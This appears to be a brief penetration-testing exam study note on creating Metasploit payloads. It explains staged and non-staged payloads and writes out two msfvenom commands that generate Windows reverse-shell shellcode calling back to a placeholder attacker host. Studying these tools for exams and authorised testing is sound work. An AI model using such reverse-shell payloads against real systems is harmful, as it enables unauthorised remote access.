## Goals
* To create MSF payloads
* Allowed in exam

## Staged vs. non-staged payloads
* List payload: `msfvenom -l payload`
* Default in MSF is staged payload.

Non-staged: Payload in one go. windows/shell_reverse_tcp
* `msfvenom -p windows/shell_reverse_tcp LHOST=attacker_ip LPORT=5678 -f python -o shell_reverse_nonstaged.py`

Staged: Payload in two parts. windows/shell/reverse_tcp
* `msfvenom -p windows/shell/reverse_tcp LHOST=attacker_ip LPORT=5678 -f python -o shell_reverse_staged.py`

